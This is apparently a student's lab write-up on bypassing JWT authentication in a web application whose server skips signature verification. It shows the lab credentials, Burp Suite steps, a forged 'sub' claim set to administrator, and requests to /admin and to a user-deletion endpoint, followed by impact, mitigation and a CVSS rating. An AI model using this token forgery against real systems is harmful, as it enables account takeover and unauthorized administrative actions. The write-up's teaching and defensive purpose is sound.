# JWT Authentication Bypass via Unverified Signature

**Name:** Siddharth R  
**Roll:** 23BCS10076  

![alt text](image.png)

## Description

The application uses JSON Web Tokens (JWTs) to manage authenticated user sessions. However, the server fails to verify the signature of JWTs before trusting their contents.

Because the signature validation process is not enforced, an attacker can modify JWT claims and impersonate arbitrary users. In this lab, the vulnerability is exploited by changing the `sub` (subject) claim from a normal user account to the administrator account.

By forging a JWT containing administrator privileges, an attacker can gain access to the administrative interface and perform privileged actions.

---

## Steps to Exploit

1. Log in using the provided credentials:

```text
Username: wiener
Password: peter
```

2. Intercept the authenticated request using Burp Suite.
3. Locate the session cookie containing a JWT.
4. Send the request to Burp Repeater.
5. Decode the JWT payload.
6. Observe the `sub` claim containing the current username.

Example:

```json
{
  "sub": "wiener"
}
```

7. Modify the claim value to:

```json
{
  "sub": "administrator"
}
```

8. Apply the changes and resend the request.
9. Change the request path to:

```text
/admin
```

10. Observe that the administrative interface becomes accessible.
11. Locate the administrative action used to delete the target user.
12. Send a request to the deletion endpoint.
13. The user account is removed and the lab is solved.

---

## Proof of Concept

### Original JWT Payload

```json
{
  "sub": "wiener"
}
```

### Modified JWT Payload

```json
{
  "sub": "administrator"
}
```

### Administrative Request

```http
GET /admin HTTP/1.1
Cookie: session=<modified-jwt>
```

### Administrative Action

```http
GET /admin/delete?username=carlos HTTP/1.1
Cookie: session=<modified-jwt>
```

### Result

```text
Administrative access granted.
Target user deleted successfully.
```

The server accepts the modified JWT despite the signature no longer being valid.

---

## Impact

- Authentication bypass.
- Privilege escalation to administrator accounts.
- Unauthorized access to sensitive functionality.
- Ability to perform administrative actions.
- Potential compromise of all user accounts.
- Complete loss of trust in the authentication mechanism.

---

## Mitigation / Remediation

1. Always verify JWT signatures before processing token contents.
2. Reject tokens with invalid or missing signatures.
3. Use strong cryptographic signing algorithms.
4. Store signing keys securely and rotate them regularly.
5. Validate all JWT claims, including issuer and expiration.
6. Implement centralized authentication and authorization controls.
7. Conduct regular security reviews of JWT implementations.

---

## CVSS Score

**CVSS v3.1 Score: 9.1 (Critical)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple token modification)

**Privileges Required:** Low (Requires access to a normal user account)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application)

**Confidentiality Impact:** High (Access to administrative and user data)

**Integrity Impact:** High (Ability to perform privileged actions)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application is vulnerable to JWT authentication bypass because it trusts JWT contents without verifying their signatures. An attacker can modify token claims and impersonate privileged users, leading to administrative access and unauthorized actions. Proper JWT signature validation is essential to maintain the integrity of the authentication system.
